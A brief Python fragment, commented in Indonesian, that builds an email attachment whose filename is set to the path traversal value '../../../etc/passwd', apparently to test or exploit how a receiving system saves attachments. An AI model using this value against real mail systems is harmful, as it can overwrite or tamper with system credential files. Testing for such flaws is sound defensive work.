from email.mime.base import MIMEBase
from email import encoders
# set filename ke ../../../etc/passwd
part = MIMEBase('application', 'octet-stream')
part.add_header('Content-Disposition', 'attachment', filename='../../../etc/passwd')